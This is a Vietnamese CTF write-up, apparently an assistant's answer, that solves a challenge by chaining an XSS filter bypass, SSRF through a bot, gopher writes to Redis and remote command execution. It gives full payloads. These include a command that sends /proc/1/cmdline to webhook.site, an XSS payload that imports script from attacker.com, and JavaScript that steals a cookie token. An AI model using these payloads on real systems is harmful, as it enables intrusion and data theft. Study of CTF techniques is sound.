


Đây là một bài CTF rất hay với chuỗi khai thác (Exploit Chain) kết hợp nhiều lỗ hổng từ XSS, SSRF đến RCE. Tác giả đã thiết kế một hướng đi khá phức tạp (Intended way), tuy nhiên do một sai sót nhỏ trong việc validate URL của Bot, chúng ta có thể làm một cách ngắn gọn hơn rất nhiều (Unintended way).

Dưới đây là phân tích chi tiết và cách giải quyết bài toán:

### Phân tích hệ thống & Lỗ hổng
1. **Dịch vụ `app` (Node.js/Bun):**
   - Chứa endpoint `/make?code=...` bị lỗi XSS. Dù đã có mảng `DISALLOWED_CHARS` chặn các ký tự `.` , `'`, `"`, `javascript`, `fetch`, `src`,... nhưng bộ lọc này bị bypass dễ dàng bằng HTML Entities và Data URIs.
   - Endpoint `/get-github` chứa lỗi SSRF khi gọi `fetch(url)` nhưng yêu cầu phải có HTTP Header `DEBUG-TOKEN` (chỉ có Bot sở hữu) và URL phải bắt đầu bằng `http(s)://raw.githubusercontent.com`.

2. **Dịch vụ `internal` (Go):**
   - Có endpoint `/healthcheck?check=...` bị lỗi **SSRF thứ 2**. Mã nguồn gọi thẳng `curl <check>` qua `exec.CommandContext`, cho phép gọi protocol `gopher://` để tương tác với Redis.
   - Có endpoint ẩn `/debug?otp=...&cmd=...` cho phép **RCE (Thực thi lệnh từ xa)** thông qua `sh -c cmd`. Để dùng được nó, Host phải là `localhost` và mã `otp` phải tồn tại trong Redis. 

3. **Dịch vụ `bot` (Playwright):**
   - Bot có cookie chứa `DEBUG_TOKEN` và sẽ tự động truy cập vào một URL do bạn gửi đến `/report/`.
   - **Lỗi logic chí mạng:** Regex validate URL của bot là `^http(|s)://.*$`. Nó cho phép truy cập *bất kỳ URL nào* bắt đầu bằng http/https thay vì giới hạn chỉ trong `http://proxy/`.

---

### Cách 1: Unintended Way (Khai thác trực tiếp qua Bot - Đơn giản nhất)
Vì Bot cho phép điều hướng đến URL bất kỳ và container `bot` nằm cùng mạng Docker với `internal`, ta có thể nhờ Bot truy cập thẳng vào dịch vụ `internal:8080` để kích hoạt SSRF mà không cần mất công XSS.

**Mục tiêu:** 
Flag được truyền qua tham số CMD khi chạy container: `CMD ["./internal", "ARA7{FAKE}"]`. Do đó flag sẽ nằm trong tệp `/proc/1/cmdline`. Ta sẽ dùng `curl` lấy nội dung tệp này và ném ra Webhook.

**Bước 1: Tạo OTP trong Redis**
Ta ép Bot gọi SSRF qua `/healthcheck` để dùng Gopher ghi `myotp` vào Redis.
Gửi payload sau vào `Enter note URL:` trên trang chủ:
```http
http://internal:8080/healthcheck?check=gopher://redis:6379/_SET%2520myotp%25201%250D%250A
```

**Bước 2: Kích hoạt RCE**
Lệnh Bash ta muốn chạy là: 
`strings /proc/1/cmdline | curl -X POST --data-binary @- http://webhook.site/YOUR_WEBHOOK_ID`

Để truyền lệnh này vào `/healthcheck` cho an toàn (chạy được qua curl nội bộ), ta cần URL Encode kép các khoảng trắng để khi Go giải mã, URL truyền cho `curl` sẽ giữ nguyên `%20`.
Gửi payload sau vào Bot (thay bằng URL webhook của bạn):
```http
http://internal:8080/healthcheck?check=http%3A%2F%2Flocalhost%3A8080%2Fdebug%3Fotp%3Dmyotp%26cmd%3Dstrings%2520%252Fproc%252F1%252Fcmdline%2520%257C%2520curl%2520-X%2520POST%2520--data-binary%2520%2540-%2520http%3A%2F%2Fwebhook.site%2FYOUR_WEBHOOK_ID
```
Sau khi Bot truy cập, flag sẽ được bắn trực tiếp vào webhook của bạn!

---

### Cách 2: Intended Way (XSS Chain - Hướng đi thiết kế của tác giả)

Nếu giải định Regex của Bot được cấu hình chặt (`^http://proxy/.*`), bạn bắt buộc phải dùng XSS. Tác giả đã cấu hình `MAX_CODE_LENGTH = 300` và chặn vô số ký tự.

**Bước 1: Bypass XSS Filter**
Ta sử dụng thẻ `<svg>` và thuộc tính `href` hỗ trợ Data URI. Bằng cách dùng HTML Entities (`&#97;` cho chữ `a` trong `javascript`), ta sẽ qua mặt mọi filter của Web:
```html
<svg><script href=data&#58;text&#47;j&#97;vascript&#44;import%28%27http%3A%2F%2Fattacker.com%2Fpayload.js%27%29></script></svg>
```
Đoạn JS thực sự chạy sẽ là `import('http://attacker.com/payload.js')` (Bạn cần host tệp payload.js trên server của bạn).

**Bước 2: Khai thác SSRF qua `/get-github`**
Trong file `payload.js` của bạn, viết JS để ăn trộm Token và gọi SSRF. Để qua mặt khâu check `url.startsWith('http://raw.githubusercontent.com')`, ta dùng DNS Subdomain trỏ về IP của server bạn: `http://raw.githubusercontent.com.attacker.com/step1`. 
```javascript
let token = document.cookie.split('debugtoken=')[1].split(';')[0];

// Gọi SSRF
fetch('/get-github', {
    method: 'POST',
    headers: { 'DEBUG-TOKEN': token, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: 'http://raw.githubusercontent.com.attacker.com/step1' })
});
```

**Bước 3: Lập Server Redirect (Attacker Server)**
Trên máy chủ `attacker.com` của bạn, cấu hình để khi `/get-github` truy cập, server trả về mã `302 Redirect` trỏ thẳng tới `http://internal:8080/healthcheck?...` (Giống các URL ở Cách 1). 
Vì Bun `fetch()` sẽ follow theo redirect, nó sẽ kích hoạt thành công SSRF chéo vào mạng nội bộ và thực thi được lệnh lấy Flag.

**Tóm lại:** Cách 1 (Unintended Way) cực kỳ nhanh gọn và chắc chắn sẽ hoạt động với mã nguồn hiện tại do lỗ hổng regex ở Bot. Bạn có thể sử dụng Cách 1 để lấy cờ ngay lập tức.